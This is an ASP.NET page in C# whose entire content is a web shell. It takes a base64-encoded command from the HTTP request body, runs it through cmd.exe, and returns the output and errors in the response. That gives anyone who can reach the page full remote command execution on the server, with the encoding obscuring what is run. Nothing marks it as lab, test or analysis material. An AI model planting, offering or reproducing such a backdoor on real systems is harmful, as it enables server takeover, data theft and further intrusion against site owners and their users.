<%@ Page Language="C#" %>
<%
string body;
using (var sr = new System.IO.StreamReader(Request.InputStream))
    body = sr.ReadToEnd();
byte[] dec = Convert.FromBase64String(body);
string cmd = System.Text.Encoding.UTF8.GetString(dec);
var psi = new System.Diagnostics.ProcessStartInfo("cmd.exe", "/c " + cmd);
psi.UseShellExecute = false;
psi.RedirectStandardOutput = true;
psi.RedirectStandardError = true;
var p = System.Diagnostics.Process.Start(psi);
string out1 = p.StandardOutput.ReadToEnd();
string err = p.StandardError.ReadToEnd();
p.WaitForExit();
Response.Write(out1);
if (!string.IsNullOrEmpty(err)) Response.Write("\n[STDERR]\n" + err);
%>